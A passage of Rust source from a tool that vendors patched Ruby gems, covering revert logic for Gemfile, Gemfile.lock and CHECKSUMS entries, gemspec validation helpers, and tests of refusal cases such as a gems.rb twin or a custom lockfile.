        if !code.ends_with(',') {
            break;
        }
    }
    joined.into()
}

/// The pre-vendor `original` line to put back over `live`, the wired line
/// as found. When the user changed the trailing comment vendor wrote, their
/// comment (and the spacing before it) replaces the original's, so a note
/// like `# CVE fix, do not bump` survives the revert. A CR line ending is
/// the original's, unless the live line's ending differs from the one
/// vendor wrote: a re-checkout changed the file's line endings since, and
/// the restored line follows the file (#1821).
fn restore_gemfile_line(live: &str, written: &str, original: &str) -> String {
    let (live_code, live_comment) = split_line_comment(live);
    let (_, written_comment) = split_line_comment(written);
    let ends_cr = if live.ends_with('\r') == written.ends_with('\r') {
        original.ends_with('\r')
    } else {
        live.ends_with('\r')
    };
    let cr = if ends_cr { "\r" } else { "" };
    if live == written || live_comment.trim() == written_comment.trim() {
        return format!("{}{cr}", original.strip_suffix('\r').unwrap_or(original));
    }
    let (original_code, _) = split_line_comment(original);
    let live_body = live.strip_suffix('\r').unwrap_or(live);
    let suffix = &live_body[live_code.trim_end().len()..];
    if suffix.trim().is_empty() {
        format!("{}{cr}", original_code.trim_end())
    } else {
        format!("{}{suffix}{cr}", original_code.trim_end())
    }
}

/// A Gemfile line split into its code and its trailing `#` comment (empty
/// when it has none), outside quotes; a CR line ending belongs to neither.
fn split_line_comment(line: &str) -> (&str, &str) {
    let body = line.strip_suffix('\r').unwrap_or(line);
    let code = gemfile::code_of(body).unwrap_or(body);
    (code, &body[code.len()..])
}

/// Restore one `gemfile_lock_spec` record. Drift leaves the lock alone in
/// full — a partial splice would corrupt it.
async fn revert_lock_record(
    files: &mut RevertFiles<'_>,
    w: &WiringRecord,
    own: &OwnGem<'_>,
) -> Result<RecordRevert, String> {
    let Some(original_lines) = wiring_string_array(w.original.as_ref()) else {
        return Ok(RecordRevert::Drifted);
    };
    let Some(new_lines) = wiring_string_array(w.new.as_ref()) else {
        return Ok(RecordRevert::Drifted);
    };
    let Some(file) = files.text(GEMFILE_LOCK).await? else {
        return Ok(RecordRevert::FileMissing);
    };
    let text = file.text();
    let Some(restored) = revert_lock_text(text, &original_lines, &new_lines) else {
        // ALREADY CONVERGED: our PATH section is gone and every pre-vendor
        // spec line is back in GEM/specs (a `bundle update` regeneration or
        // an earlier partial revert) — not drift, nothing to write.
        return Ok(
            if lock_record_converged(text, &original_lines, &new_lines) {
                RecordRevert::Done
            } else {
                RecordRevert::Drifted
            },
        );
    };
    if let Some(why) = own.lock_refusal(&original_lines, &new_lines) {
        return Err(own.refused(w, why));
    }
    file.set(restored);
    Ok(RecordRevert::Done)
}

/// True when the lock already holds the record's reverted state: no PATH
/// section carries vendor's `remote:` line and every spec-block line of the
/// pre-vendor original is present, but for the blocks of platforms bundler
/// has since removed from the lock ([`removed_platforms`]).
fn lock_record_converged(text: &str, original_lines: &[String], new_lines: &[String]) -> bool {
    // A record whose `new` lost its `remote:` line is malformed, never
    // converged (the tampered-ledger matrix pins it as drift).
    let Some(remote_line) = new_lines.get(1).filter(|l| l.starts_with("  remote: ")) else {
        return false;
    };
    let lines: Vec<String> = text.split('\n').map(str::to_string).collect();
    if find_path_section(&lines, remote_line).is_some() {
        return false;
    }
    let Some((gs, ge)) = record_gem_section(&lines, record_source_remote(original_lines)) else {
        return false;
    };
    let gem = &lines[gs..ge];
    let spec_block = locked_spec_block(&lines, original_lines);
    !spec_block.is_empty() && spec_block.iter().all(|l| gem.contains(l))
}

/// The spec-block lines of a `gemfile_lock_spec` record's pre-vendor
/// `original` that a revert restores to the lock `lines`: all of them, but
/// for the blocks of platforms bundler has since removed from the lock
/// ([`removed_platforms`]).
fn locked_spec_block<'a>(lines: &[String], original_lines: &'a [String]) -> Vec<&'a String> {
    let removed = removed_platforms(lines, original_lines);
    let mut locked = Vec::new();
    // Whether the block being read (an entry and its dependency lines) is
    // one of a platform the lock no longer holds.
    let mut skip = false;
    for line in original_lines.iter().filter(|l| l.starts_with("    ")) {
        if at_indent(line, 4).is_some() {
            skip = spec_entry(line)
                .is_some_and(|(name, token)| removed.iter().any(|(n, t)| n == name && t == token));
        }
        if !skip {
            locked.push(line);
        }
    }
    locked
}

/// The platform builds (`(name, "<version>-<platform>")`) of a gem
/// vendored as platform gems that bundler has removed from the lock `lines`
/// since: the entries of the `gemfile_lock_spec` record's pre-vendor
/// `original_lines` the lock holds nothing of, neither a spec entry in any
/// section nor a CHECKSUMS line. That is what `bundle lock
/// --remove-platform` leaves of a platform (it drops the platform's spec
/// and its CHECKSUMS line together, #2283), so a revert has nothing of that
/// platform to put back.
///
/// Empty unless the lock is what such a removal leaves of the record:
///
/// * the record is of platform builds (a RubyGems version holds no `-`, so
///   a plain `name (version)` entry is never one);
/// * every spec entry and CHECKSUMS line of the gem in the lock is an entry
///   the record names. Another build in their place (a platform respelled
///   by a re-lock, a hand edit) or a line that names the gem and does not
///   parse is not a removal, and the records are judged as they stand;
/// * the lock still holds a spec entry of the record. A lock that names no
///   build of it lost more than a platform.
fn removed_platforms(lines: &[String], original_lines: &[String]) -> Vec<(String, String)> {
    let recorded: Vec<(&str, &str)> = original_lines
        .iter()
        .filter_map(|l| spec_entry(l))
        .collect();
    let Some(&(name, _)) = recorded.first() else {
        return Vec::new();
    };
    if recorded.iter().any(|(_, token)| !token.contains('-')) {
        return Vec::new();
    }
    let names_gem = |entry: &str| {
        entry
            .strip_prefix(name)
            .is_some_and(|rest| rest.starts_with(" ("))
    };
    let checksums = section_span(lines, "CHECKSUMS");
    let mut spec_held: Vec<(&str, &str)> = Vec::new();
    let mut checksum_held: Vec<(&str, &str)> = Vec::new();
    for (i, line) in lines.iter().enumerate() {
        let in_checksums = checksums.is_some_and(|(start, end)| (start + 1..end).contains(&i));
        let (entry, held) = if in_checksums {
            (at_indent(line, 2), &mut checksum_held)
        } else {
            (at_indent(line, 4), &mut spec_held)
        };
        if !entry.is_some_and(names_gem) {
            continue;
        }
        let parsed = match in_checksums {
            true => checksum_entry(line),
            false => spec_entry(line),
        };
        match parsed.filter(|entry| recorded.contains(entry)) {
            Some(entry) => held.push(entry),
            None => return Vec::new(),
        }
    }
    if spec_held.is_empty() {
        return Vec::new();
    }
    recorded
        .into_iter()
        .filter(|entry| !spec_held.contains(entry) && !checksum_held.contains(entry))
        .map(|(name, token)| (name.to_string(), token.to_string()))
        .collect()
}

fn wiring_string_array(v: Option<&Value>) -> Option<Vec<String>> {
    v?.as_array()?
        .iter()
        .map(|x| x.as_str().map(str::to_string))
        .collect()
}

/// Restore one `gemfile_lock_checksum` record: the registry CHECKSUMS line
/// (`sha256=` token and all) goes back over the bare path-form line vendor
/// wrote. Restoring is not optional polish — a bare entry left on a
/// registry-sourced gem hard-fails `BUNDLE_FROZEN=true bundle install`
/// (exit 16) and plain installs rewrite the lock to refill the token (churn);
/// the token is not recomputable offline (spike `bare-checksum-registry-gem`
/// pair). The search is confined to the CHECKSUMS section so a coincidental
/// identical line elsewhere (e.g. a DEPENDENCIES entry) is never clobbered.
/// The line vendor wrote being gone is drift — unless the registry line it
/// replaced is already back, or bundler removed the line's platform from
/// the lock (convergence), left alone either way.
async fn revert_lock_checksum_record(
    files: &mut RevertFiles<'_>,
    w: &WiringRecord,
    own: &OwnGem<'_>,
) -> Result<RecordRevert, String> {
    // Each line vendor wrote, with the registry line it replaced: the one
    // pair of a ruby-platform gem, or (arrays) one pair per platform entry
    // of a gem vendored as platform gems, matched by their `name (token)`.
    let pairs: Vec<(String, Option<String>)> = match (w.new.as_ref(), w.original.as_ref()) {
        (Some(Value::String(written)), original) => vec![(
            written.clone(),
            original.and_then(Value::as_str).map(str::to_string),
        )],
        (Some(written @ Value::Array(_)), original) => {
            let (Some(written), Some(originals)) = (
                wiring_string_array(Some(written)),
                original.map_or(Some(Vec::new()), |o| wiring_string_array(Some(o))),
            ) else {
                return Ok(RecordRevert::Drifted);
            };
            written
                .into_iter()
                .map(|line| {
                    let entry = checksum_entry(&line);
                    let original = originals
                        .iter()
                        .find(|o| entry.is_some() && checksum_entry(o) == entry)
                        .cloned();
                    (line, original)
                })
                .collect()
        }
        _ => return Ok(RecordRevert::Drifted),
    };
    let Some(file) = files.text(GEMFILE_LOCK).await? else {
        return Ok(RecordRevert::FileMissing);
    };
    let mut lines: Vec<String> = file.text().split('\n').map(str::to_string).collect();
    let Some((ck_start, ck_end)) = section_span(&lines, "CHECKSUMS") else {
        // ALREADY CONVERGED: a lock without a CHECKSUMS section carries no
        // checksum for the gem at all, so there is no line left to restore.
        return Ok(RecordRevert::Done);
    };
    // The platforms bundler removed from the lock since, by the lock
    // record's own reading of it (the checksum record holds only the lines
    // vendor rewrote, not every build the lock held).
    let removed = own
        .entry
        .wiring
        .iter()
        .find(|record| record.kind == LOCK_WIRING_KIND)
        .and_then(|record| wiring_string_array(record.original.as_ref()))
        .map(|original_lines| removed_platforms(&lines, &original_lines))
        .unwrap_or_default();
    // Every pair is judged before the lock text is replaced, so one drifted
    // line leaves the others as found.
    let mut restored = false;
    for (written, original) in &pairs {
        let original = original.as_deref();
        let Some(i) = (ck_start + 1..ck_end).find(|&i| lines[i] == *written) else {
            // ALREADY CONVERGED: the registry line vendor replaced is back.
            if original.is_some_and(|orig| (ck_start + 1..ck_end).any(|i| lines[i] == orig)) {
                continue;
            }
            // ALREADY CONVERGED: bundler removed the platform from the lock
            // (`bundle lock --remove-platform`), spec and CHECKSUMS line
            // together, and the lock record restores no spec of it (#2283).
            if checksum_entry(written)
                .is_some_and(|(name, token)| removed.iter().any(|(n, t)| n == name && t == token))
            {
                continue;
            }
            return Ok(RecordRevert::Drifted);
        };
        let Some(original) = original else {
            // A re-vendor rides the checksum record forward with `original: None`
            // for the caller's carry-forward to fill. When the chain has no
            // registry line to fill FROM — the pre-vendor entry was ALREADY the
            // bare path form (vendor then recorded no checksum wiring at all) —
            // there is nothing to restore: the bare line still standing IS the
            // pre-vendor state, not drift.
            continue;
        };
        if !own.is_checksum(written) || !own.is_checksum(original) {
            return Err(own.refused(w, NOT_OUR_CHECKSUM));
        }
        lines[i] = original.to_string();
        restored = true;
    }
    if restored {
        file.set(lines.join("\n"));
    }
    Ok(RecordRevert::Done)
}

/// Pure splice reversing [`edit_lock`]: drop the PATH section vendor emitted,
/// move the spec block back into GEM/specs at its sorted position, and
/// restore (or delete) the DEPENDENCIES entry. The block of a platform
/// bundler has since removed from the lock stays out ([`removed_platforms`]).
/// All preconditions are checked BEFORE any mutation so drift never yields a
/// half-restored lock; `None` means "drifted, leave the lock alone".
fn revert_lock_text(text: &str, original_lines: &[String], new_lines: &[String]) -> Option<String> {
    let (new_dep_line, path_lines) = new_lines.split_last()?;
    let remote_line = path_lines.get(1)?;
    if !remote_line.starts_with("  remote: ") {
        return None;
    }
    let source_remote = record_source_remote(original_lines);
    let old_dep_line = original_lines
        .iter()
        .find(|l| l.starts_with("  ") && !l[2..].starts_with(' ') && !l.starts_with("  remote: "));

    let mut lines: Vec<String> = text.split('\n').map(str::to_string).collect();
    // Read off the lock as found: the drain below takes the entries with it.
    let spec_block = locked_spec_block(&lines, original_lines);
    let our_name = spec_entry_name(spec_block.first()?)?.to_string();

    // Preconditions on the untouched lines.
    let (path_start, path_end) = find_path_section(&lines, remote_line)?;
    if !lines.iter().any(|l| l == new_dep_line) {
        return None;
    }
    {
        let (gs, ge) = record_gem_section(&lines, source_remote)?;
        (gs..ge).find(|&i| lines[i] == "  specs:")?;
    }

    // 1. Drop the PATH section (incl. its trailing blank separator).
    lines.drain(path_start..path_end);

    // 2. Spec block back into GEM/specs, sorted by entry name (bundler keeps
    // specs alphabetized; the block came out of a sorted list), in the GEM
    // section it was lifted from.
    let (gs, ge) = record_gem_section(&lines, source_remote)?;
    let specs_idx = (gs..ge).find(|&i| lines[i] == "  specs:")?;
    let mut insert_at = specs_idx + 1;
    let mut i = specs_idx + 1;
    while i < ge {
        let line = &lines[i];
        if line.is_empty() {
            break;
        }
        match spec_entry_name(line) {
            Some(n) if n > our_name.as_str() => break,
            Some(_) => {
                i += 1;
                while i < ge && lines[i].starts_with("      ") {
                    i += 1;
                }
                insert_at = i;
            }
            None => i += 1,
        }
    }
    lines.splice(
        insert_at..insert_at,
        spec_block.iter().map(|l| (*l).clone()),
    );

    // 3. DEPENDENCIES entry: restore the original line, or delete the one we
    // added for a transitive gem.
    let dep_idx = lines.iter().position(|l| l == new_dep_line)?;
    match old_dep_line {
        Some(orig) => lines[dep_idx] = orig.clone(),
        None => {
            lines.remove(dep_idx);
        }
    }

    Some(lines.join("\n"))
}

/// Find the PATH section containing exactly `remote_line` (there may be
/// several PATH sections; only ours is touched).
fn find_path_section(lines: &[String], remote_line: &str) -> Option<(usize, usize)> {
    let mut from = 0;
    while let Some(off) = lines[from..].iter().position(|l| l.as_str() == "PATH") {
        let start = from + off;
        let mut end = start + 1;
        while end < lines.len() {
            let l = &lines[end];
            if !l.is_empty() && !l.starts_with(' ') {
                break;
            }
            end += 1;
        }
        if lines[start..end].iter().any(|l| l.as_str() == remote_line) {
            return Some((start, end));
        }
        from = end;
    }
    None
}

// ── shared helpers ───────────────────────────────────────────────────────────

/// The one shared gemspec line-scanner: locate a `.{attr}` mention in `line`
/// and return what follows it (leading-whitespace-trimmed), or `None`.
///
/// `anchored` additionally requires the mention to OPEN the line as
/// `<receiver>.{attr}` with a plain-identifier receiver (`s.summary = …`,
/// `  spec.authors= …`). Anchoring makes a preceding comment marker
/// impossible, so anchored callers scan RAW lines with no comment-stripping —
/// stripping at `#` would truncate inside string literals and misjudge
/// `s.summary = "#1 Ruby web server"` as missing. A mention whose attr
/// continues as a longer identifier (`.extensions_dir`, `.authors` when
/// looking for `.author`) is never a match. Only the FIRST mention per line
/// is examined — one attribute per line is the shape `Specification#to_ruby`
/// emits. Parsing ruby for real would need a ruby.
fn attr_mention<'a>(line: &'a str, attr: &str, anchored: bool) -> Option<&'a str> {
    let needle = format!(".{attr}");
    let idx = line.find(&needle)?;
    if anchored {
        let receiver = line[..idx].trim_start();
        if receiver.is_empty()
            || !receiver
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '@'))
        {
            return None;
        }
    }
    let after = &line[idx + needle.len()..];
    if after
        .chars()
        .next()
        .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_')
    {
        return None;
    }
    Some(after.trim_start())
}

/// Textual heuristic for `s.extensions = […]` / `spec.extensions << …` style
/// declarations (comment-stripped per line — a commented-out declaration is
/// not one; the truncation caveat in [`attr_mention`] only loses this
/// refusal's nicer error, never safety, because a match REFUSES). A miss —
/// e.g. extensions assigned through interpolation tricks — falls through,
/// which likewise only loses the nicer error.
pub(crate) fn gemspec_declares_extensions(spec_text: &str) -> bool {
    for raw in spec_text.lines() {
        let line = raw.split('#').next().unwrap_or("");
        if let Some(after) = attr_mention(line, "extensions", false) {
            if (after.starts_with('=') && !after.starts_with("=="))
                || after.starts_with("<<")
                || after.starts_with("+=")
                || after.starts_with(".push")
                || after.starts_with(".concat")
            {
                return true;
            }
        }
    }
    false
}

/// Every RHS assigned to any of the `attrs` aliases at a line start
/// (assignments only — `==` comparisons don't count), via [`attr_mention`].
fn gemspec_attr_rhs<'a>(spec_text: &'a str, attrs: &[&str]) -> Vec<&'a str> {
    let mut out = Vec::new();
    for raw in spec_text.lines() {
        for attr in attrs {
            if let Some(after) = attr_mention(raw, attr, true) {
                if let Some(rhs) = after.strip_prefix('=') {
                    if !rhs.starts_with('=') {
                        out.push(rhs.trim());
                    }
                }
            }
        }
    }
    out
}

/// Does any line assign one of the `attrs` aliases? Pass every alias rubygems
/// accepts for the attribute (`["authors", "author"]`, `["licenses",
/// "license"]`).
fn gemspec_assigns_attr(spec_text: &str, attrs: &[&str]) -> bool {
    !gemspec_attr_rhs(spec_text, attrs).is_empty()
}

/// Textually: does this `authors` RHS collapse to NO String elements?
/// Rubygems' `authors=` writer keeps only Strings (`grep(String)`), so `[]`,
/// `nil`, `[nil]`, and empty word-arrays (`%w[]`) all yield an empty authors
/// list — the hard `authors may not be empty` error — while `[""]` keeps its
/// String and validates. Fail-open: anything not demonstrably empty passes
/// (a `[42]` would slip through, but `to_ruby` never emits one and bundler
/// still reports it — the heuristic only loses the nicer error).
fn authors_rhs_collapses_empty(rhs: &str) -> bool {
    let cleaned = rhs.replace(".freeze", "");
    let cleaned = cleaned.trim();
    let body = cleaned
        .strip_prefix("%w")
        .or_else(|| cleaned.strip_prefix("%W"))
        .unwrap_or(cleaned);
    !body
        .split(|c: char| c.is_whitespace() || matches!(c, '[' | ']' | '(' | ')' | ','))
        .any(|tok| !tok.is_empty() && tok != "nil")
}

/// The rubygems-REQUIRED attributes a stub gemspec must assign for bundler to
/// accept it as a path source, returned as the list it is missing (empty =
/// valid). Every bundler major validates path-source gemspecs, so a stub
/// missing these bricks every later `bundle install`.
///
/// The bar is EMPIRICAL, verified against rubygems 3.3 / 3.5 / 3.6
/// (`Gem::Specification#validate`, both packaging modes, in the bundler
/// 1.17 / 2.7 / 4.0 era images):
///
/// * `summary` — hard `missing value for attribute summary` ONLY when never
///   assigned. The `summary=` writer coerces `nil`/`""` to a present value
///   (empty is at most a warning), so ANY assignment line satisfies it.
/// * `authors` — hard `authors may not be empty` when never assigned (the
///   singular `author =` alias counts) or when every assignment textually
///   collapses to no String elements ([`authors_rhs_collapses_empty`]).
///
/// A missing `licenses` is only a rubygems WARNING, deliberately not checked
/// here (callers may mention it in advisory text via
/// [`gemspec_assigns_attr`]). Fail-open by construction: only a stub that
/// demonstrably fails the bar is flagged, so a legitimate stub always passes
/// and is written byte-verbatim.
fn gemspec_missing_required_attrs(spec_text: &str) -> Vec<&'static str> {
    let mut missing = Vec::new();
    if !gemspec_assigns_attr(spec_text, &["summary"]) {
        missing.push("summary");
    }
    let author_rhs = gemspec_attr_rhs(spec_text, &["authors", "author"]);
    if author_rhs.is_empty()
        || author_rhs
            .iter()
            .all(|rhs| authors_rhs_collapses_empty(rhs))
    {
        missing.push("authors");
    }
    missing
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::hash::git_sha256::compute_git_sha256_from_bytes;
    use crate::manifest::schema::PatchFileInfo;
    use crate::patch::apply::VerifyStatus;
    use crate::vendor::common::{backup_dir_for, swap_sibling_for};
    use crate::vendor::state::VENDOR_MARKER_FILE;
    use std::collections::HashMap;
    use std::path::PathBuf;

    const UUID: &str = "9f6b2c4e-1d3a-4f6b-8c2d-7e5a9b1c3d5f";
    const PURL: &str = "pkg:gem/rack@3.2.6";
    const PRISTINE: &[u8] = b"module Rack\n  VERSION = \"3.2.6\"\nend\n";
    const PATCHED: &[u8] = b"module Rack\n  SOCKET_PATCHED = true\n  VERSION = \"3.2.6\"\nend\n";

    const GEMSPEC: &str = "Gem::Specification.new do |s|\n  s.name = \"rack\"\n  s.version = \"3.2.6\"\n  s.summary = \"a modular Ruby web server interface\"\n  s.authors = [\"Rack maintainers\"]\n  s.require_paths = [\"lib\"]\nend\n";

    const GEMFILE_DIRECT: &str =
        "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n";
    const GEMFILE_TRANSITIVE: &str = "source \"https://rubygems.org\"\n\ngem \"puma\"\n";

    const LOCK_DIRECT: &str = "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n  rack (~> 3.1)\n\nBUNDLED WITH\n   2.5.22\n";
    const LOCK_TRANSITIVE: &str = "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n\nBUNDLED WITH\n   2.5.22\n";

    fn copy_rel() -> String {
        format!(".socket/vendor/gem/{UUID}/rack-3.2.6")
    }

    /// Fixture: a gem home (gems/ + specifications/ siblings), a bundler
    /// project (Gemfile + Gemfile.lock), and a blobs dir with the patched
    /// bytes. Returns (tmp, project_root, installed_dir, blobs, record).
    async fn fixture(
        gemfile: &str,
        lock: &str,
    ) -> (tempfile::TempDir, PathBuf, PathBuf, PathBuf, PatchRecord) {
        let dir = tempfile::tempdir().unwrap();
        let base = dir.path();

        let installed = base.join("gem_home/gems/rack-3.2.6");
        tokio::fs::create_dir_all(installed.join("lib"))
            .await
            .unwrap();
        tokio::fs::write(installed.join("lib/rack.rb"), PRISTINE)
            .await
            .unwrap();
        let specs = base.join("gem_home/specifications");
        tokio::fs::create_dir_all(&specs).await.unwrap();
        tokio::fs::write(specs.join("rack-3.2.6.gemspec"), GEMSPEC)
            .await
            .unwrap();

        let root = base.join("project");
        tokio::fs::create_dir_all(&root).await.unwrap();
        tokio::fs::write(root.join(GEMFILE), gemfile).await.unwrap();
        tokio::fs::write(root.join(GEMFILE_LOCK), lock)
            .await
            .unwrap();

        let before = compute_git_sha256_from_bytes(PRISTINE);
        let after = compute_git_sha256_from_bytes(PATCHED);
        let blobs = base.join("blobs");
        tokio::fs::create_dir_all(&blobs).await.unwrap();
        tokio::fs::write(blobs.join(&after), PATCHED).await.unwrap();

        let mut files = HashMap::new();
        files.insert(
            "lib/rack.rb".to_string(),
            PatchFileInfo {
                before_hash: before,
                after_hash: after,
                mode: None,
            },
        );
        let record = PatchRecord {
            uuid: UUID.to_string(),
            exported_at: "2026-06-09T00:00:00Z".to_string(),
            files,
            vulnerabilities: HashMap::new(),
            description: String::new(),
            license: String::new(),
            tier: String::new(),
        };
        (dir, root, installed, blobs, record)
    }

    fn unwrap_done(o: VendorOutcome) -> (ApplyResult, Option<VendorEntry>, Vec<VendorWarning>) {
        match o {
            VendorOutcome::Done {
                result,
                entry,
                warnings,
            } => (result, entry, warnings),
            VendorOutcome::Refused { code, detail } => panic!("refused: {code}: {detail}"),
        }
    }

    fn unwrap_refused(o: VendorOutcome) -> (&'static str, String) {
        match o {
            VendorOutcome::Refused { code, detail } => (code, detail),
            VendorOutcome::Done { result, .. } => panic!("not refused: {result:?}"),
        }
    }

    /// The download plan's gate names exactly the gems whose vendor call asks
    /// the patch service for a grant: none it refuses first (a native
    /// platform, an installed dir that is not the gem's, a non-canonical
    /// uuid), not the empty patch's no-op, and — once vendored — not the
    /// in-sync re-run.
    #[tokio::test]
    async fn service_preflight_names_exactly_the_gems_that_ask_for_a_grant() {
        use crate::vendor::test_support::{
            empty_patch, mount_no_results, plan_matches_grants, service_cfg, with_uuid, Borrowed,
            PLAN_UUID_B, PLAN_UUID_C,
        };
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let root = root.as_path();
        let server = wiremock::MockServer::start().await;
        mount_no_results(&server).await;
        let cfg = service_cfg(&server.uri(), crate::vendor::VendorSource::Service, false);
        let sources = PatchSources::blobs_only(&blobs);
        let cases = [
            (PURL, record.clone()),
            (
                "pkg:gem/rack@3.2.6?platform=x86_64-linux",
                with_uuid(&record, PLAN_UUID_B),
            ),
            (PURL, with_uuid(&record, "not-a-uuid")),
            ("pkg:gem/absent@1.0.0", with_uuid(&record, PLAN_UUID_C)),
            (PURL, empty_patch(&record, PLAN_UUID_C)),
        ];
        let installed = &installed;
        let gate = |purl: String, rec: PatchRecord| -> Borrowed<'_, bool> {
            Box::pin(async move {
                service_preflight(&purl, installed, root, &rec)
                    .await
                    .is_some()
            })
        };
        let vendor = |purl: String, rec: PatchRecord| -> Borrowed<'_, VendorOutcome> {
            let (sources, cfg) = (&sources, &cfg);
            Box::pin(async move {
                crate::vendor::test_support::vendor_gem(
                    &purl,
                    installed.as_path(),
                    root,
                    &rec,
                    sources,
                    "2026-06-09T00:00:00Z",
                    false,
                    false,
                    Some(cfg),
                )
                .await
            })
        };
        let planned = plan_matches_grants(&server, &cases, gate, vendor).await;
        assert_eq!(planned, vec![UUID.to_string()]);
        // A failed download leaves the same package eligible on retry.
        let rerun = plan_matches_grants(&server, &cases[..1], gate, vendor).await;
        assert_eq!(rerun, planned);
    }

    async fn run_vendor(
        root: &Path,
        blobs: &Path,
        installed: &Path,
        record: &PatchRecord,
        dry_run: bool,
    ) -> VendorOutcome {
        run_vendor_purl(PURL, root, blobs, installed, record, dry_run).await
    }

    /// [`run_vendor`] with a caller-chosen purl (e.g. a `?platform=` variant).
    async fn run_vendor_purl(
        purl: &str,
        root: &Path,
        blobs: &Path,
        installed: &Path,
        record: &PatchRecord,
        dry_run: bool,
    ) -> VendorOutcome {
        let sources = PatchSources::blobs_only(blobs);
        crate::vendor::test_support::vendor_gem(
            purl,
            installed,
            root,
            record,
            &sources,
            "2026-06-09T00:00:00Z",
            dry_run,
            false,
            None,
        )
        .await
    }

    /// Simulate the CLI caller's `persist_vendor_entry` carry-forward: fill
    /// the replacement entry's `original: None` holes from the entry being
    /// replaced, by wiring identity (file, kind, key).
    fn carry_forward_originals(prev: &VendorEntry, next: &mut VendorEntry) {
        for rec in &mut next.wiring {
            if rec.action == WiringAction::Rewritten && rec.original.is_none() {
                if let Some(p) = prev
                    .wiring
                    .iter()
                    .find(|p| p.file == rec.file && p.kind == rec.kind && p.key == rec.key)
                {
                    rec.original = p.original.clone();
                }
            }
        }
    }

    fn expected_lock_direct() -> String {
        format!(
            "PATH\n  remote: {rel}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n  rack (= 3.2.6)!\n\nBUNDLED WITH\n   2.5.22\n",
            rel = copy_rel()
        )
    }

    /// #341: a `gems.rb` beside the Gemfile is the manifest bundler loads
    /// ("Multiple gemfiles ... ignoring them in favor of gems.rb"). Wiring
    /// the ignored Gemfile reported success while bundler installed the
    /// upstream gem; vendor must refuse before any write instead.
    #[tokio::test]
    async fn gems_rb_twin_is_refused_before_any_write() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::write(root.join("gems.rb"), GEMFILE_DIRECT)
            .await
            .unwrap();
        tokio::fs::write(root.join("gems.locked"), LOCK_DIRECT)
            .await
            .unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_not_loaded");
        assert!(detail.contains("gems.rb"), "{detail}");
        for (file, want) in [
            (GEMFILE, GEMFILE_DIRECT),
            (GEMFILE_LOCK, LOCK_DIRECT),
            ("gems.rb", GEMFILE_DIRECT),
            ("gems.locked", LOCK_DIRECT),
        ] {
            assert_eq!(
                tokio::fs::read_to_string(root.join(file)).await.unwrap(),
                want
            );
        }
        assert!(!root.join(".socket/vendor").exists());
    }

    /// #390: `bundle config set --local gemfile Gemfile.next` makes bundler
    /// load `Gemfile.next` (+ `Gemfile.next.lock`); wiring `Gemfile` left the
    /// loaded manifest unpatched. Refused before any write.
    #[tokio::test]
    async fn bundle_gemfile_naming_another_manifest_is_refused() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::write(root.join("Gemfile.next"), GEMFILE_DIRECT)
            .await
            .unwrap();
        tokio::fs::write(root.join("Gemfile.next.lock"), LOCK_DIRECT)
            .await
            .unwrap();
        tokio::fs::create_dir_all(root.join(".bundle"))
            .await
            .unwrap();
        tokio::fs::write(
            root.join(".bundle/config"),
            "---\nBUNDLE_GEMFILE: \"Gemfile.next\"\n",
        )
        .await
        .unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_not_loaded");
        assert!(detail.contains("Gemfile.next"), "{detail}");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(".socket/vendor").exists());
    }

    /// #749: bundler 4's `bundle config set lockfile custom.lock` makes
    /// bundler read `custom.lock`, which vendored mode never wires: wiring
    /// `Gemfile.lock` would leave the lock bundler installs from untouched.
    /// Refused before any write.
    #[tokio::test]
    async fn a_bundler4_custom_lockfile_is_refused() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::write(root.join("custom.lock"), LOCK_DIRECT)
            .await
            .unwrap();
        tokio::fs::create_dir_all(root.join(".bundle"))
            .await
            .unwrap();
        tokio::fs::write(
            root.join(".bundle/config"),
            "---\nBUNDLE_LOCKFILE: \"custom.lock\"\n",
        )
        .await
        .unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_not_loaded");
        assert!(detail.contains("custom.lock"), "{detail}");
        assert!(
            detail.contains("bundle config unset --local lockfile"),
            "{detail}"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(".socket/vendor").exists());
    }

    /// #1477: bundler 4's Gemfile `lockfile "custom.lock"` call makes
    /// bundler read `custom.lock` just like the setting does, so it is
    /// refused the same way, before any write.
    #[tokio::test]
    async fn a_bundler4_gemfile_lockfile_call_is_refused() {
        let gemfile = format!("lockfile \"custom.lock\"\n{GEMFILE_DIRECT}");
        let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
        tokio::fs::write(root.join("custom.lock"), LOCK_DIRECT)
            .await
            .unwrap();

        let (code, detail) =
